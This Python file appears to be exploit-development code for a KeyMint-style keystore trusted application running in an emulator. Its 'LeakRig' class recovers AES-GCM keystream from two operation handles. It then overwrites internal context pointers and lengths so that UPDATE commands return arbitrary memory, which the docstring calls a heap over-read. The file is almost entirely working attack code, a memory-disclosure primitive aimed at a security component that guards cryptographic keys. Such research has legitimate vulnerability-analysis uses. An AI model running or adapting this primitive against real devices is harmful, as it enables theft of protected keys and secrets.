import struct
from km_exp import run_cmd, cbor_uint, cbor_map, cbor_bstr
from km_uc import BASE

NEG_NONCE = b'\x3a' + struct.pack('>I', 0x6ffffc16)


def full_body(res):
    rsp = res['rsp_bytes']
    blen = struct.unpack('<I', rsp[4:8])[0]
    return rsp[8:8 + blen]


def parse_cbor(data, pos=0):
    b0 = data[pos]
    pos += 1
    mt = b0 >> 5
    ai = b0 & 0x1f
    if ai < 24:
        val = ai
    elif ai == 24:
        val = data[pos]
        pos += 1
    elif ai == 25:
        val = struct.unpack_from('>H', data, pos)[0]
        pos += 2
    elif ai == 26:
        val = struct.unpack_from('>I', data, pos)[0]
        pos += 4
    elif ai == 27:
        val = struct.unpack_from('>Q', data, pos)[0]
        pos += 8
    else:
        raise ValueError(f'unsupported cbor ai {ai} at {pos-1}')
    if mt == 0:
        return val, pos
    if mt == 1:
        return -1 - val, pos
    if mt == 2:
        return data[pos:pos + val], pos + val
    if mt == 5:
        out = {}
        for _ in range(val):
            k, pos = parse_cbor(data, pos)
            v, pos = parse_cbor(data, pos)
            out[k] = v
        return out, pos
    raise ValueError(f'unsupported mt {mt}')


def tag24_bytes(res):
    body = full_body(res)
    m, _ = parse_cbor(body, 0)
    return m.get(0x24, b''), m


class LeakRig:
    """Two-handle GCM keystream factory + corrupted UPDATE leak rig (in-memory field setup)."""
    def __init__(self, km):
        self.km = km
        params = [(0x10000002, 32), (0x30000003, 128), (0x20000001, 1), (0x20000004, 0x20),
                  (0x30000008, 128), (0x20000006, 1), (0x700001f7, 0)]
        body = cbor_map([(cbor_uint(0x16), cbor_uint(len(params)))] +
                        [(cbor_uint(t), cbor_uint(v)) for t, v in params])
        r = run_cmd(km, 0x2108, body, rsp_size=0x8000)
        assert r['status'] == 0, hex(r['status'])
        self.kb = r['rbody']
        self.nonce = b'\x33' * 12
        self.h_B, self.l2_B = self._begin()
        self.h_L, self.l2_L = self._begin()
        self.known16 = bytes((i * 7 + 3) & 0xff for i in range(16))
        for h in (self.h_B, self.h_L):
            self._update(h, self.known16)
        # verify both overflow_buf primed with known16
        for l2 in (self.l2_B, self.l2_L):
            bp, cp, up = struct.unpack('<QQQ', bytes(km.uc.mem_read(l2 + 0x2b8, 24)))
            assert up == 16 and bytes(km.uc.mem_read(bp, 16)) == self.known16
        self.KS = bytearray()
        self.ks_recovered_end = 0  # contiguous KS recovered from cursor 0 to here
        self.cur_L = 0             # cctx keystream byte cursor on H_L (after prime = 0)

    def _begin(self):
        km = self.km
        b_op = [(cbor_uint(0x16), cbor_uint(5)),
                (cbor_uint(0x20000001), cbor_uint(1)),
                (cbor_uint(0x20000004), cbor_uint(0x20)),
                (cbor_uint(0x20000006), cbor_uint(1)),
                (cbor_uint(0x300003eb), cbor_uint(128)),
                (NEG_NONCE, cbor_bstr(self.nonce)),
                (cbor_uint(0x17), cbor_bstr(self.kb))]
        bres = run_cmd(km, 0x210f, cbor_map(b_op), rsp_size=0x8000)
        assert bres['status'] == 0, (hex(bres['status']), km.km_errs[-3:])
        h = struct.unpack('>Q', bres['rbody'][-8:])[0]
        ht = km._r(0x545b8, 0x200)
        for i in range(16):
            s = struct.unpack_from('<QQQQ', ht, i * 0x20)
            if s[0] == h:
                return h, s[2]
        raise RuntimeError('handle not found')

    def _update(self, h, inb, rsp_size=0x20000):
        body = cbor_map([(cbor_uint(0x22), cbor_uint(h)), (cbor_uint(0x23), cbor_bstr(inb))])
        r = run_cmd(self.km, 0x2111, body, rsp_size=rsp_size)
        assert r['status'] == 0, (hex(r['status']), self.km.km_errs[-3:])
        return r

    def _w32(self, va, v):
        self.km.uc.mem_write(va, struct.pack('<I', v & 0xffffffff))

    def _w64(self, va, v):
        self.km.uc.mem_write(va, struct.pack('<Q', v & 0xffffffffffffffff))

    def _factory_extend(self, min_needed):
        km = self.km
        in_len = 0x3f00
        while self.ks_recovered_end < min_needed:
            self._w32(self.l2_B + 0x254, 1)
            self._w32(self.l2_B + 0x25c, 0x20)
            self._w64(self.l2_B + 0x2a8, 0)
            self._w64(self.l2_B + 0x290, 0)
            self._w64(self.l2_B + 0x2c0, 16)
            self._w64(self.l2_B + 0x2c8, 16)
            inb = bytes(((i * 13 + 5) & 0xff) for i in range(in_len))
            r = self._update(self.h_B, inb)
            out = tag24_bytes(r)[0]
            assert len(out) == 16 + in_len, (len(out), 16 + in_len)
            seg = bytes(a ^ b for a, b in zip(out[:16], self.known16)) + bytes(a ^ b for a, b in zip(out[16:], inb))
            self.KS.extend(seg)
            self.ks_recovered_end += len(seg)
        assert self.ks_recovered_end == len(self.KS)

    def leak(self, P, L, touch_ptr=True, in_len=16):
        """Read L raw bytes from P on H_L. If touch_ptr=False, leaves l2+0x2b8 pointer untouched (heap over-read)."""
        km = self.km
        self._factory_extend(self.cur_L + L + in_len)
        self._w32(self.l2_L + 0x254, 1)
        self._w32(self.l2_L + 0x25c, 0x20)
        self._w64(self.l2_L + 0x2a8, 0)
        self._w64(self.l2_L + 0x290, 0)
        if touch_ptr:
            self._w64(self.l2_L + 0x2b8, P)
        self._w64(self.l2_L + 0x2c0, L)
        self._w64(self.l2_L + 0x2c8, L)
        inb = b'\x00' * in_len
        r = self._update(self.h_L, inb)
        out = tag24_bytes(r)[0]
        raw = bytes(a ^ b for a, b in zip(out[:L], bytes(self.KS[self.cur_L:self.cur_L + L])))
        self.cur_L += L + in_len
        return raw, out, r
